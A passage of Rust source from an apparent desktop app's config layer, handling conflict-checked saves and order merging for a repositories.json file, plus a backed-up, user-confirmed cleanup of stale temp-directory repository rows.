                        serde_json::from_value::<crate::agent_health::ManagedSessionState>(value)
                            .ok()
                    })
                });
            // The rest of the managed state needs a parent; this mark does not.
            if managed.as_ref().is_some_and(|managed| managed.spawned) {
                state.spawned_agents.insert(identity.to_string());
            }
            if let Some(parent) = tab
                .get("parentTuicSession")
                .and_then(serde_json::Value::as_str)
            {
                state
                    .session_maps
                    .session_parent
                    .insert(identity.to_string(), parent.to_string());
                managed
                    .unwrap_or_else(crate::agent_health::ManagedSessionState::legacy_unknown)
                    .restore(state, identity, None);
            }
            let Some(role) = tab
                .get("orchestrator")
                .and_then(serde_json::Value::as_object)
            else {
                return;
            };
            let Some(name) = role.get("name").and_then(serde_json::Value::as_str) else {
                return;
            };
            state.peer_agents.insert(
                identity.to_string(),
                crate::state::PeerAgent {
                    tuic_session: identity.to_string(),
                    mcp_session_id: String::new(),
                    name: name.to_string(),
                    project: role
                        .get("project")
                        .and_then(serde_json::Value::as_str)
                        .map(str::to_string),
                    registered_at: crate::launch_service::identity::now_unix_ms(),
                },
            );
            state.orchestrator_peers.insert(identity.to_string());
        });
    }
}

/// A repository record with `DERIVED_BRANCH_FIELDS` removed, for the conflict
/// comparison only. Records without entries come back unchanged, so this is
/// safe to apply to any repo record shape.
fn repository_intent_view(value: &Option<serde_json::Value>) -> Option<serde_json::Value> {
    let mut record = value.clone()?;
    // Clients do not own role metadata and may omit it in a fresh tab snapshot.
    visit_saved_terminals(&mut record, |tab| {
        if let Some(tab) = tab.as_object_mut() {
            tab.remove("orchestrator");
            tab.remove("parentTuicSession");
            tab.remove("managedSessionState");
        }
    });
    for key in REPOSITORY_ENTRY_KEYS {
        let Some(entries) = record.get_mut(key).and_then(|b| b.as_object_mut()) else {
            continue;
        };
        for entry in entries.values_mut() {
            if let Some(fields) = entry.as_object_mut() {
                for name in DERIVED_BRANCH_FIELDS {
                    fields.remove(name);
                }
            }
        }
    }
    Some(record)
}

/// Does `current` still hold what this client expected to overwrite?
///
/// Deliberately weaker than equality for repos: a derived field that drifted
/// under us is not a competing edit. Renames, ordering, grouping and every other
/// field a human sets stay fully guarded.
fn matches_expected_record(
    collection: &str,
    current: Option<&serde_json::Value>,
    expected: &Option<serde_json::Value>,
) -> bool {
    if collection != "repos" {
        return json_option_eq(current, expected);
    }
    repository_intent_view(&current.cloned()) == repository_intent_view(expected)
}

fn apply_keyed_repository_mutations(
    document: &mut serde_json::Map<String, serde_json::Value>,
    collection: &str,
    mutations: &[KeyedRepositoryMutation],
) -> Result<bool, RepositorySaveError> {
    if mutations.is_empty() {
        return Ok(false);
    }

    let records = document
        .entry(collection.to_string())
        .or_insert_with(|| serde_json::Value::Object(serde_json::Map::new()))
        .as_object_mut()
        .ok_or_else(|| RepositorySaveError::Invalid(format!("'{collection}' must be an object")))?;
    let mut seen = std::collections::HashSet::new();
    let mut changed = false;

    for mutation in mutations {
        if mutation.id.is_empty() {
            return Err(RepositorySaveError::Invalid(format!(
                "{collection} record id must not be empty"
            )));
        }
        if !seen.insert(mutation.id.as_str()) {
            return Err(RepositorySaveError::Invalid(format!(
                "duplicate {collection} mutation for '{}'",
                mutation.id
            )));
        }
        validate_keyed_value(collection, &mutation.id, &mutation.before)?;
        validate_keyed_value(collection, &mutation.id, &mutation.after)?;

        let current = records.get(&mutation.id);
        // Exact on purpose: a change confined to derived fields is still a change
        // worth writing, so the cache keeps moving. It just may no longer manufacture
        // a conflict below.
        if json_option_eq(current, &mutation.after) {
            continue;
        }
        if !matches_expected_record(collection, current, &mutation.before) {
            let kind = if collection == "repos" {
                "repository"
            } else {
                "group"
            };
            return Err(RepositorySaveError::Conflict(format!(
                "{kind} '{}' changed in another window; reload before retrying",
                mutation.id
            )));
        }

        match &mutation.after {
            Some(after) => {
                records.insert(mutation.id.clone(), after.clone());
            }
            None => {
                records.remove(&mutation.id);
            }
        }
        changed = true;
    }

    Ok(changed)
}

fn string_order(
    value: &serde_json::Value,
    field: &str,
) -> Result<Vec<String>, RepositorySaveError> {
    serde_json::from_value(value.clone()).map_err(|_| {
        RepositorySaveError::Invalid(format!(
            "'{field}' before/after values must be string arrays"
        ))
    })
}

fn filtered_order(order: &[String], keep: &std::collections::HashSet<&str>) -> Vec<String> {
    order
        .iter()
        .filter(|id| keep.contains(id.as_str()))
        .cloned()
        .collect()
}

fn reordered_relative_to(base: &[String], other: &[String]) -> bool {
    let other_ids: std::collections::HashSet<&str> = other.iter().map(String::as_str).collect();
    let base_ids: std::collections::HashSet<&str> = base.iter().map(String::as_str).collect();
    filtered_order(base, &other_ids) != filtered_order(other, &base_ids)
}

/// Apply only membership changes from `before -> after` to an independently
/// ordered list. New IDs are inserted beside the nearest surviving neighbour
/// from `after`; if there is no common anchor they append deterministically.
fn apply_order_membership_delta(result: &mut Vec<String>, before: &[String], after: &[String]) {
    result.retain(|id| !before.contains(id) || after.contains(id));

    for (index, id) in after.iter().enumerate() {
        if before.contains(id) || result.contains(id) {
            continue;
        }

        let previous = after[..index]
            .iter()
            .rev()
            .find_map(|candidate| result.iter().position(|existing| existing == candidate));
        if let Some(previous) = previous {
            result.insert(previous + 1, id.clone());
            continue;
        }

        let next = after[index + 1..]
            .iter()
            .find_map(|candidate| result.iter().position(|existing| existing == candidate));
        if let Some(next) = next {
            result.insert(next, id.clone());
        } else {
            result.push(id.clone());
        }
    }
}

/// Three-way merge for `repoOrder`/`groupOrder`. Independent additions and
/// removals compose. Two clients that reorder the same pre-existing IDs must
/// agree on their relative order; otherwise the caller receives a conflict.
fn merge_repository_order(
    field: &str,
    before: &[String],
    after: &[String],
    current: &[String],
) -> Result<Vec<String>, RepositorySaveError> {
    if current == before || current == after {
        return Ok(if current == before {
            after.to_vec()
        } else {
            current.to_vec()
        });
    }

    let client_reordered = reordered_relative_to(before, after);
    let concurrent_reordered = reordered_relative_to(before, current);
    if client_reordered && concurrent_reordered {
        let common: std::collections::HashSet<&str> = before
            .iter()
            .filter(|id| after.contains(id) && current.contains(id))
            .map(String::as_str)
            .collect();
        if filtered_order(after, &common) != filtered_order(current, &common) {
            return Err(RepositorySaveError::Conflict(format!(
                "{field} was reordered differently in another window; reload before retrying"
            )));
        }
    }

    let mut merged = if client_reordered && !concurrent_reordered {
        let mut desired = after.to_vec();
        apply_order_membership_delta(&mut desired, before, current);
        desired
    } else {
        let mut latest = current.to_vec();
        apply_order_membership_delta(&mut latest, before, after);
        latest
    };
    // Old files may already contain duplicate order entries. Do not propagate
    // them into a newly merged result, but preserve first-occurrence order.
    let mut seen = std::collections::HashSet::new();
    merged.retain(|id| seen.insert(id.clone()));
    Ok(merged)
}

fn apply_order_mutation(
    document: &mut serde_json::Map<String, serde_json::Value>,
    field: &str,
    mutation: &Option<RepositoryFieldMutation>,
) -> Result<bool, RepositorySaveError> {
    let Some(mutation) = mutation else {
        return Ok(false);
    };
    let before = string_order(&mutation.before, field)?;
    let after = string_order(&mutation.after, field)?;
    let current = document
        .get(field)
        .map(|value| string_order(value, field))
        .transpose()?
        .unwrap_or_default();
    let merged = merge_repository_order(field, &before, &after, &current)?;
    if merged == current {
        return Ok(false);
    }
    document.insert(field.to_string(), serde_json::json!(merged));
    Ok(true)
}

fn valid_active_repo_path(value: &serde_json::Value) -> bool {
    value.is_null() || value.as_str().is_some()
}

fn apply_active_repository_mutation(
    document: &mut serde_json::Map<String, serde_json::Value>,
    mutation: &Option<RepositoryFieldMutation>,
) -> Result<bool, RepositorySaveError> {
    let Some(mutation) = mutation else {
        return Ok(false);
    };
    if !valid_active_repo_path(&mutation.before) || !valid_active_repo_path(&mutation.after) {
        return Err(RepositorySaveError::Invalid(
            "'activeRepoPath' before/after values must be a string or null".to_string(),
        ));
    }
    let current = document
        .get("activeRepoPath")
        .cloned()
        .unwrap_or(serde_json::Value::Null);
    if current == mutation.after {
        return Ok(false);
    }
    if current != mutation.before {
        return Err(RepositorySaveError::Conflict(
            "active repository changed in another window; reload before retrying".to_string(),
        ));
    }
    document.insert("activeRepoPath".to_string(), mutation.after.clone());
    Ok(true)
}

fn apply_repository_mutation_batch(
    value: &mut serde_json::Value,
    batch: &RepositoryMutationBatch,
) -> Result<bool, RepositorySaveError> {
    if batch.mutation_version != REPOSITORY_MUTATION_VERSION {
        return Err(RepositorySaveError::Invalid(format!(
            "unsupported mutationVersion {}",
            batch.mutation_version
        )));
    }
    if value.is_null() {
        *value = serde_json::Value::Object(serde_json::Map::new());
    }
    let document = value.as_object_mut().ok_or_else(|| {
        RepositorySaveError::Invalid("repositories.json root must be an object".to_string())
    })?;

    let mut changed = false;
    changed |= apply_keyed_repository_mutations(document, "repos", &batch.repos)?;
    changed |= apply_keyed_repository_mutations(document, "groups", &batch.groups)?;
    changed |= apply_order_mutation(document, "repoOrder", &batch.repo_order)?;
    changed |= apply_active_repository_mutation(document, &batch.active_repo_path)?;
    changed |= apply_order_mutation(document, "groupOrder", &batch.group_order)?;
    Ok(changed)
}

pub(crate) fn repository_file() -> PathBuf {
    config_dir().join(REPOSITORIES_FILE)
}

/// Paths of the registered repositories: the keys of the `repos` map (the single
/// owner of that shape is `repositories.json`, see `src/stores/repositories.ts`).
pub(crate) fn registered_repo_paths() -> Vec<String> {
    load_repositories()
        .get("repos")
        .and_then(|r| r.as_object())
        .map(|obj| obj.keys().cloned().collect())
        .unwrap_or_default()
}

type RepositoryFileKey = (PathBuf, u64, Option<std::time::SystemTime>, u64);

/// What `repositories.json` registers on this machine (no `connectionId`).
#[derive(Default)]
struct LocalRepositories {
    paths: Vec<String>,
    /// The repositories and the folders of their workspaces, as registered.
    folders: Vec<String>,
}

type LocalRepositoriesCache = Option<(RepositoryFileKey, std::sync::Arc<LocalRepositories>)>;

static LOCAL_REPOSITORIES: std::sync::LazyLock<std::sync::Mutex<LocalRepositoriesCache>> =
    std::sync::LazyLock::new(Default::default);

#[cfg(test)]
thread_local! {
    static LOCAL_REPOSITORY_READS: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

/// Paths of the repositories on this machine (no `connectionId`).
pub(crate) fn local_repository_paths() -> Vec<String> {
    local_repositories().paths.clone()
}

/// The registered folders on this machine: the repositories and their workspaces.
pub(crate) fn local_project_folders() -> Vec<String> {
    local_repositories().folders.clone()
}

/// The local repositories, parsed from
/// `repositories.json` only when the file changed. The attention snapshot asked
/// about 0.7 times a second and each time read and parsed ~350 KB. Every writer
/// replaces the file atomically, so its size, mtime or inode moves.
fn local_repositories() -> std::sync::Arc<LocalRepositories> {
    let path = repository_file();
    let key = std::fs::metadata(&path).ok().map(|m| {
        #[cfg(unix)]
        let inode = std::os::unix::fs::MetadataExt::ino(&m);
        #[cfg(not(unix))]
        let inode = 0;
        (path.clone(), m.len(), m.modified().ok(), inode)
    });
    let mut cache = LOCAL_REPOSITORIES
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner);
    if let (Some(key), Some((cached, local))) = (&key, cache.as_ref())
        && key == cached
    {
        return local.clone();
    }
    #[cfg(test)]
    LOCAL_REPOSITORY_READS.with(|count| count.set(count.get() + 1));
    let mut local = LocalRepositories::default();
    for (path, repo) in load_repositories()["repos"]
        .as_object()
        .into_iter()
        .flatten()
    {
        if repo["connectionId"].as_str().is_some() {
            continue;
        }
        local.paths.push(path.clone());
        local.folders.push(path.clone());
        let workspaces = repo["workspaces"].as_object().into_iter().flatten();
        local
            .folders
            .extend(workspaces.filter_map(|(_, w)| w["worktreePath"].as_str().map(str::to_string)));
    }
    let local = std::sync::Arc::new(local);
    *cache = key.map(|key| (key, local.clone()));
    local
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_repositories() -> serde_json::Value {
    load_json_config_from_path(&repository_file())
}

/// Apply a repository mutation delta.
///
/// `Ok(true)` means the document actually moved and was written; `Ok(false)` means
/// the delta was already applied, so disk is untouched. Callers use that to decide
/// whether to announce `repositories-changed` — a no-op save must not wake every
/// other client.
pub(crate) fn save_repositories_request(
    config: serde_json::Value,
) -> Result<bool, RepositorySaveError> {
    let batch: RepositoryMutationBatch = serde_json::from_value(config).map_err(|error| {
        RepositorySaveError::Invalid(format!("could not decode delta: {error}"))
    })?;
    let file: ConfigFile<serde_json::Value> = ConfigFile::at_path(repository_file());
    let mut mutation_error = None;
    let result =
        file.update_with_strict(
            |value| match apply_repository_mutation_batch(value, &batch) {
                Ok(changed) => Ok((changed, changed)),
                Err(error) => {
                    mutation_error = Some(error);
                    Err("repository mutation rejected".to_string())
                }
            },
        );
    match (result, mutation_error) {
        (Ok(changed), _) => Ok(changed),
        (Err(_), Some(error)) => Err(error),
        (Err(error), None) => Err(RepositorySaveError::Io(error)),
    }
}

/// Retract durable restore records before publishing workspace removal.
/// The locked update preserves unrelated clients' repository edits.
pub(crate) fn retract_removed_workspace(
    repo_path: &str,
    workspace_id: &str,
) -> Result<bool, String> {
    ConfigFile::<serde_json::Value>::at_path(repository_file()).update_with_strict(|doc| {
        let Some(repo) = doc["repos"][repo_path].as_object_mut() else {
            return Ok((false, false));
        };
        // Deleting a branch in the main checkout does not remove that checkout.
        if ["workspaces", "branches"].iter().any(|key| {
            repo.get(*key)
                .and_then(|rows| rows[workspace_id]["worktreePath"].as_str())
                == Some(repo_path)
        }) {
            return Ok((false, false));
        }
        let mut changed = false;
        for key in ["workspaces", "branches"] {
            if let Some(workspaces) = repo.get_mut(key).and_then(serde_json::Value::as_object_mut) {
                changed |= workspaces.remove(workspace_id).is_some();
            }
        }
        if let Some(placements) = repo
            .get_mut("declaredWorktrees")
            .and_then(serde_json::Value::as_object_mut)
        {
            let before = placements.len();
            placements
                .retain(|_, placement| placement["workspaceId"].as_str() != Some(workspace_id));
            changed |= before != placements.len();
        }
        for key in ["activeWorkspaceId", "activeBranch"] {
            if repo.get(key).and_then(serde_json::Value::as_str) == Some(workspace_id) {
                repo.insert(key.into(), serde_json::Value::Null);
                changed = true;
            }
        }
        Ok((changed, changed))
    })
}

/// Reply of a repositories save, identical over IPC and `PUT /config/repositories`.
/// `generation` is the settings generation the write was announced under, so the
/// writer can recognise the echo of its own save; `None` when nothing changed and
/// nothing was announced.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
pub(crate) struct RepositorySaveReply {
    pub(crate) generation: Option<u64>,
}

/// Save a mutation batch and announce it when it changed the document — the one
/// path both transports take, so their replies and announcements cannot drift.
pub(crate) fn save_and_announce_repositories(
    state: &crate::state::AppState,
    mut config: serde_json::Value,
) -> Result<RepositorySaveReply, RepositorySaveError> {
    let _saved_coordinator_roles = state.bots.saved_coordinator_roles.lock();
    if let Some(mutations) = config
        .get_mut("repos")
        .and_then(serde_json::Value::as_array_mut)
    {
        for mutation in mutations {
            if let Some(record) = mutation.get_mut("after") {
                visit_saved_terminals(record, |tab| {
                    let identity = tab.get("tuicSession").and_then(serde_json::Value::as_str);
                    let role =
                        identity.and_then(|identity| saved_orchestrator_role(state, identity));
                    let parent = identity.and_then(|identity| {
                        state
                            .session_maps
                            .session_parent
                            .get(identity)
                            .or_else(|| {
                                state
                                    .live_pty_for_peer(identity)
                                    .as_deref()
                                    .and_then(|pty| state.session_maps.session_parent.get(pty))
                            })
                            .map(|parent| parent.value().clone())
                    });
                    let managed = identity
                        .filter(|identity| {
                            parent.is_some() || state.spawned_agents.contains(*identity)
                        })
                        .map(|identity| {
                            crate::agent_health::ManagedSessionState::capture(
                                state,
                                identity,
                                state.live_pty_for_peer(identity).as_deref(),
                                parent.is_some(),
                            )
                        });
                    if let Some(tab) = tab.as_object_mut() {
                        tab.remove("managedSessionState");
                        if let Some(managed) = managed {
                            tab.insert(
                                "managedSessionState".into(),
                                serde_json::to_value(managed).expect("managed state serialization"),
                            );
                        }
                        tab.remove("orchestrator");
                        tab.remove("parentTuicSession");
                        if let Some(role) = role {
                            tab.insert("orchestrator".into(), role);
                        }
                        if let Some(parent) = parent {
                            tab.insert(
                                "parentTuicSession".into(),
                                serde_json::Value::String(parent),
                            );
                        }
                    }
                });
            }
        }
    }
    let changed = save_repositories_request(config)?;
    Ok(RepositorySaveReply {
        generation: changed.then(|| state.notify_repositories_changed()),
    })
}

/// Desktop IPC twin of `PUT /config/repositories`.
///
/// Takes `AppState` only to announce the write: one backend serves the desktop
/// WebView, the browser and the PWA at once, and until this event existed a
/// successful save told the other clients nothing, so their compare-and-swap
/// baseline stayed stale until a conflict taught them otherwise.
#[cfg(feature = "desktop")]
#[tauri::command]
pub(crate) fn save_repositories(
    state: tauri::State<'_, std::sync::Arc<crate::state::AppState>>,
    config: serde_json::Value,
) -> Result<RepositorySaveReply, String> {
    save_and_announce_repositories(&state, config).map_err(|error| error.to_string())
}

#[cfg(test)]
pub(crate) fn replace_repositories_for_test(config: serde_json::Value) -> Result<(), String> {
    ConfigFile::<serde_json::Value>::at_path(repository_file()).save(&config)
}

/// Roots this project's own tooling and agent worktrees have been observed
/// writing throwaway shell-repo rows under — story 763-d219's live evidence:
/// 15 ghost rows under macOS temp roots and `$HOME/Gits/.tmp`. Deliberately a
/// fixed, narrow allowlist: a path outside these roots never qualifies as a
/// stale-temp candidate no matter how empty the rest of its record looks,
/// because a legitimate repository that is merely offline, unmounted, or on a
/// different drive must survive the classifier unchanged.
fn recognized_temp_roots() -> Vec<PathBuf> {
    tuic_core::temp_paths::recognized_temp_roots()
}

/// `Path::starts_with` compares path COMPONENTS, so it does not collapse a
/// `..` the way the filesystem would: `/tmp/../legit`'s components are
/// `[RootDir, "tmp", ParentDir, "legit"]`, and that sequence still literally
/// starts with `[RootDir, "tmp"]` even though the path it names is `/legit`,
/// entirely outside any temp root. The candidate path never exists on disk
/// (that is the first classifier check), so it cannot be `canonicalize`d to
/// resolve the traversal honestly — refusing to classify any path containing
/// a `..` component is the only safe answer, not a false negative to worry
/// about: a legitimate repository's registered path is never written with a
/// literal `..` in it in the first place.
fn is_under_recognized_temp_root(path: &str) -> bool {
    let candidate = PathBuf::from(path);
    if candidate
        .components()
        .any(|c| matches!(c, std::path::Component::ParentDir))
    {
        return false;
    }
    recognized_temp_roots()
        .iter()
        .any(|root| !root.as_os_str().is_empty() && candidate.starts_with(root))
        && !tuic_core::temp_paths::is_under_temp_roots(
            &candidate,
            tuic_core::temp_paths::persistent_fixture_roots(),
        )
}

/// One candidate the classifier found — enough for the frontend to preview
/// and name the exact scope before the user confirms a repair (see
/// `repair_stale_temp_repositories_request`, which re-validates every path
/// named here against the document on disk before touching anything).
#[derive(Debug, Clone, Serialize)]
pub(crate) struct StaleTempCandidate {
    pub(crate) path: String,
    #[serde(rename = "displayName")]
    pub(crate) display_name: String,
}

fn json_is_absent_or_empty_array(value: Option<&serde_json::Value>) -> bool {
    match value {
        None => true,
        Some(serde_json::Value::Null) => true,
        Some(serde_json::Value::Array(a)) => a.is_empty(),
        Some(_) => false,
    }
}

fn json_is_present_non_null(value: Option<&serde_json::Value>) -> bool {
    !matches!(value, None | Some(serde_json::Value::Null))
}

fn metadata_error_proves_missing(error: &std::io::Error) -> bool {
    error.kind() == std::io::ErrorKind::NotFound
}

/// A repository record classifies as a "stale-temp" ghost only when ALL of the
/// following hold — this mirrors the live-evidence shape of the 15 ghost rows
/// exactly, and is intentionally an ALL-of test rather than a heuristic score:
/// a record failing even one check is left alone, so a legitimate repository
/// entry (offline, unmounted, or simply not yet reconnected) always survives.
///
/// 1. The local path does not exist.
/// 2. The path falls under a [`recognized_temp_roots`] root.
/// 3. `isGitRepo` is explicitly `false` (never merely absent/true).
/// 4. There is exactly one workspace, and it is shell-only: no live or saved
///    terminals, no last-active terminal, no diffstat/commit/merge state, no
///    parent, no run command, no CI auto-heal.
/// 5. The repository carries no user metadata: default UI booleans
///    (`collapsed`/`parked` false), and no `connectionId`/`initials`.
fn classify_stale_temp_repo(path: &str, repo: &serde_json::Value) -> Option<StaleTempCandidate> {
    let obj = repo.as_object()?;

    match std::fs::metadata(path) {
        Ok(_) => return None, // local path exists — never a candidate.
        Err(error) if metadata_error_proves_missing(&error) => {}
        Err(_) => return None, // permission/I/O uncertainty is not proof of absence.
    }
    if !is_under_recognized_temp_root(path) {
        return None;
    }
    if obj.get("isGitRepo").and_then(|v| v.as_bool()) != Some(false) {
        return None;
    }

    let workspaces = obj.get("workspaces")?.as_object()?;
    if workspaces.len() != 1 {
        return None;
    }
    let (_, workspace) = workspaces.iter().next()?;
    let ws = workspace.as_object()?;

    // Require the workspace to say EXPLICITLY that it is shell-only — absent
    // or `false` both survive. `isShell` is the one positive signal the
    // classifier has that a workspace was never a real checkout; every other
    // check here is a negative absence test, so this one stays strict on
    // purpose rather than defaulting an unmarked record into "probably fine".
    if ws.get("isShell").and_then(|v| v.as_bool()) != Some(true) {
        return None;
    }
    if !json_is_absent_or_empty_array(ws.get("terminals")) {
        return None;
    }
    if !json_is_absent_or_empty_array(ws.get("savedTerminals")) {
        return None;
    }
    if json_is_present_non_null(ws.get("lastActiveTerminal")) {
        return None;
    }
    if json_is_present_non_null(ws.get("parentRepoPath")) {
        return None;
    }
    if json_is_present_non_null(ws.get("runCommand")) {
        return None;
    }
    if json_is_present_non_null(ws.get("ciAutoHeal")) {
        return None;
    }
    if json_is_present_non_null(ws.get("lastCommitTs")) {
        return None;
    }
    let additions = ws.get("additions").and_then(|v| v.as_i64()).unwrap_or(0);
    let deletions = ws.get("deletions").and_then(|v| v.as_i64()).unwrap_or(0);
    if additions != 0 || deletions != 0 {
        return None;
    }
    if ws.get("isMerged").and_then(|v| v.as_bool()) == Some(true) {
        return None;
    }

    if obj.get("collapsed").and_then(|v| v.as_bool()) == Some(true) {
        return None;
    }
    if obj.get("parked").and_then(|v| v.as_bool()) == Some(true) {
        return None;
    }
    if json_is_present_non_null(obj.get("connectionId")) {
        return None;
    }
    if obj
        .get("initials")
        .and_then(|v| v.as_str())
        .is_some_and(|s| !s.is_empty())
    {
        return None;
    }

    let display_name = obj
        .get("displayName")
        .and_then(|v| v.as_str())
        .filter(|s| !s.is_empty())
        .unwrap_or(path)
        .to_string();
    Some(StaleTempCandidate {
        path: path.to_string(),
        display_name,
    })
}

fn classify_all_stale_temp_repos(document: &serde_json::Value) -> Vec<StaleTempCandidate> {
    let Some(repos) = document.get("repos").and_then(|v| v.as_object()) else {
        return Vec::new();
    };
    let mut candidates: Vec<StaleTempCandidate> = repos
        .iter()
        .filter_map(|(path, repo)| classify_stale_temp_repo(path, repo))
        .collect();
    candidates.sort_by(|a, b| a.path.cmp(&b.path));
    candidates
}

/// Preview the exact scope a repair would touch, without mutating anything.
/// Reads `repositories.json` fresh from disk so the preview always reflects
/// the current document, whichever client last wrote it.
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn list_stale_temp_repository_candidates() -> Vec<StaleTempCandidate> {
    classify_all_stale_temp_repos(&load_repositories())
}

/// What a repair actually did — named exactly, so a caller (and its tests)
/// can assert on the scope rather than trust a bare success flag.
#[derive(Debug, Clone, Serialize)]
pub(crate) struct StaleTempRepairSummary {
    pub(crate) removed: Vec<String>,
    #[serde(rename = "backupPath")]
    pub(crate) backup_path: String,
}

/// User-explicit repair: remove exactly the rows named in `paths`, and only
/// those rows, from `repositories.json` — never an implicit/global sweep of
/// every non-existent path.
///
/// Re-validates EVERY requested path against the classifier using the
/// document as it stands on disk *right now*, inside the same file lock as
/// the write. A path that no longer classifies (reconnected, edited, or never
/// stale to begin with — a stale preview, a race with another client, or a
/// caller that skipped the preview) fails the WHOLE request before anything
/// is written: this is one versioned transactional delta, not a best-effort
/// sweep, so a partially-stale request must not silently repair the rest.
///
/// An exact backup of the pre-repair document is written to
/// `repositories.repair-backup-<UTC timestamp>.json` in the config directory
/// before the mutation. That backup is deliberately a human recovery artifact
/// for *after* a successful repair the user wants to undo — it is not what
/// makes a *failed* write safe. `ConfigFile::write_atomic` (temp file +
/// fsync + rename) already guarantees a failed write never partially
/// overwrites the live document, so there is nothing to "restore" in that
/// case: the original file was never touched. Recorded as a deliberate design
/// trade-off in story 763-d219's worklog rather than layering a second,
/// redundant restore-on-failure path on top of an already-atomic write.
pub(crate) fn repair_stale_temp_repositories_request(
    paths: Vec<String>,
) -> Result<StaleTempRepairSummary, String> {
    if paths.is_empty() {
        return Err("repair_stale_temp_repositories: no paths named".to_string());
    }
    // Dedupe up front, preserving first-occurrence order: a caller repeating a
    // path (a double-click, a retried request) must not echo it twice in
    // `summary.removed`, and downstream this is the single list every other
    // step iterates — no second place that could disagree on how many rows
    // this request actually names.
    let mut seen = std::collections::HashSet::with_capacity(paths.len());
    let paths: Vec<String> = paths
        .into_iter()
        .filter(|p| seen.insert(p.clone()))
        .collect();
    let requested: std::collections::HashSet<&str> = paths.iter().map(String::as_str).collect();

    let file: ConfigFile<serde_json::Value> = ConfigFile::at_path(repository_file());
    file.update_with_strict(|doc| {
        if doc.is_null() {
            *doc = serde_json::Value::Object(serde_json::Map::new());
        }
        let root = doc
            .as_object_mut()
            .ok_or_else(|| "repositories.json root must be an object".to_string())?;
        let repos = root
            .get("repos")
            .and_then(|v| v.as_object())
            .cloned()
            .unwrap_or_default();

        let mut invalid = Vec::new();
        for path in &paths {
            let matches_now = repos
                .get(path.as_str())
                .is_some_and(|repo| classify_stale_temp_repo(path, repo).is_some());
            if !matches_now {
                invalid.push(path.clone());
            }
        }
        if !invalid.is_empty() {
            return Err(format!(
                "repair refused — no longer a stale-temp candidate on disk (reload and retry): {}",
                invalid.join(", ")
            ));
        }

        // Backup taken from the exact document this repair is about to mutate,
        // written before any mutation, inside the same file lock — no window
        // where a concurrent writer could land between backup and mutation.
        let backup_json = serde_json::to_string_pretty(doc).map_err(|e| e.to_string())?;
        let timestamp = chrono::Utc::now().format("%Y%m%dT%H%M%S%.3fZ");
        let backup_path = config_dir().join(format!("repositories.repair-backup-{timestamp}.json"));
        persist_atomic(&backup_path, backup_json.as_bytes())?;

        let root = doc.as_object_mut().expect("validated as an object above");
        if let Some(repos) = root.get_mut("repos").and_then(|v| v.as_object_mut()) {
            for path in &paths {
                repos.remove(path);
            }
        }
        if let Some(order) = root.get_mut("repoOrder").and_then(|v| v.as_array_mut()) {
            order.retain(|v| v.as_str().is_none_or(|p| !requested.contains(p)));
        }
        if let Some(groups) = root.get_mut("groups").and_then(|v| v.as_object_mut()) {
            for group in groups.values_mut() {
                if let Some(order) = group
                    .as_object_mut()
                    .and_then(|g| g.get_mut("repoOrder"))
                    .and_then(|v| v.as_array_mut())
                {
                    order.retain(|v| v.as_str().is_none_or(|p| !requested.contains(p)));
                }
            }
        }
        if let Some(active) = root.get("activeRepoPath").and_then(|v| v.as_str())
            && requested.contains(active)
        {
            root.insert("activeRepoPath".to_string(), serde_json::Value::Null);
        }

        Ok((
            StaleTempRepairSummary {
                removed: paths.clone(),
                backup_path: backup_path.to_string_lossy().to_string(),
            },
            true,
        ))
    })
}

/// Desktop IPC twin of `POST /config/repositories/stale-temp` — see
/// `save_repositories` above for why the state param exists: a successful
/// repair is a document change every other open window must re-read.
#[cfg(feature = "desktop")]
#[tauri::command]
pub(crate) fn repair_stale_temp_repositories(
    state: tauri::State<'_, std::sync::Arc<crate::state::AppState>>,
    paths: Vec<String>,
) -> Result<StaleTempRepairSummary, String> {
    let summary = repair_stale_temp_repositories_request(paths)?;
    state.notify_repositories_changed();
    Ok(summary)
}

// Pane layout (typed geometry validated by the shared Rust owner)
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_pane_layout() -> serde_json::Value {
    load_json_config(PANE_LAYOUT_FILE)
}

pub(crate) fn save_pane_layout(
    base: serde_json::Value,
    layout: serde_json::Value,
) -> Result<(), String> {
    crate::settings::ui_owners::save_delta(PANE_LAYOUT_FILE, base, layout, false)
}

// Prompt library
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_prompt_library() -> PromptLibraryConfig {
    load_json_config(PROMPT_LIBRARY_FILE)
}

pub(crate) fn save_prompt_library(
    base: PromptLibraryConfig,
    config: PromptLibraryConfig,
) -> Result<(), String> {
    let file: ConfigFile<PromptLibraryConfig> = ConfigFile::new(PROMPT_LIBRARY_FILE);
    file.save_delta(&base, &config)
}

mod ideas;
pub(crate) use ideas::{add_idea, list_ideas, update_idea};

// Notes (opaque JSON with backend-owned keyed mutations)
//
// Unlike every other config this one FAILS instead of defaulting: the frontend refuses to
// persist until a load succeeds, so an unreadable notes.json can no longer be silently
// replaced by an empty array on the next mutation (GH #107).
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_notes() -> Result<serde_json::Value, String> {
    ideas::load_notes()
}

pub(crate) fn save_notes(base: serde_json::Value, config: serde_json::Value) -> Result<(), String> {
    ideas::save_notes(base, config)
}

// Activity center (opaque JSON — schema owned by frontend)
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_activity() -> serde_json::Value {
    load_json_config(ACTIVITY_FILE)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn save_activity(
    base: serde_json::Value,
    items: serde_json::Value,
) -> Result<(), String> {
    let file: ConfigFile<serde_json::Value> = ConfigFile::new(ACTIVITY_FILE);
    file.save_delta(&base, &items)
}

// Keybindings (typed action/key records validated by the shared Rust owner)
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_keybindings() -> serde_json::Value {
    load_json_config(KEYBINDINGS_FILE)
}

pub(crate) fn save_keybindings(
    base: serde_json::Value,
    config: serde_json::Value,
) -> Result<(), String> {
    crate::settings::ui_owners::save_delta(KEYBINDINGS_FILE, base, config, true)
}

// Agents config
pub(crate) fn read_agent_run_configs() -> Vec<AgentRunConfigSummary> {
    // Discovery reads saved profiles without running launch configuration migrations.
    let config = read_agents_config();
    config
        .saved_run_configs()
        .into_iter()
        .map(AgentRunConfigSummary::from)
        .collect()
}

#[cfg_attr(feature = "desktop", tauri::command)]
